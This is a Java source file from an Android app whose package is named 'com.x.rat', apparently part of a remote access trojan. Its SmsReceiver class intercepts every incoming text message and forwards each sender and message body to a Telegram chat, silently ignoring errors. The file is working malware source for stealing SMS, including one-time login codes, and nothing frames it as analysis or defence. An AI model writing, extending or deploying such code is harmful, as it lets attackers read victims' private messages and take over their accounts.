package com.x.rat;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.telephony.SmsMessage;

public class SmsReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context context, Intent intent) {
        if (intent.getAction() != null && intent.getAction().equals("android.provider.Telephony.SMS_RECEIVED")) {
            Bundle bundle = intent.getExtras();
            if (bundle != null) {
                try {
                    Object[] pdus = (Object[]) bundle.get("pdus");
                    if (pdus != null) {
                        StringBuilder sb = new StringBuilder("📩 NEW SMS\n\n");
                        for (Object pdu : pdus) {
                            SmsMessage sms = SmsMessage.createFromPdu((byte[]) pdu);
                            String sender = sms.getOriginatingAddress();
                            String body = sms.getMessageBody();
                            sb.append("From: ").append(sender).append("\n");
                            sb.append("Body: ").append(body).append("\n\n");
                        }
                        Telegram.sendText(Long.parseLong(Telegram.CHAT), sb.toString());
                    }
                } catch (Exception ignored) {}
            }
        }
    }
                                          }
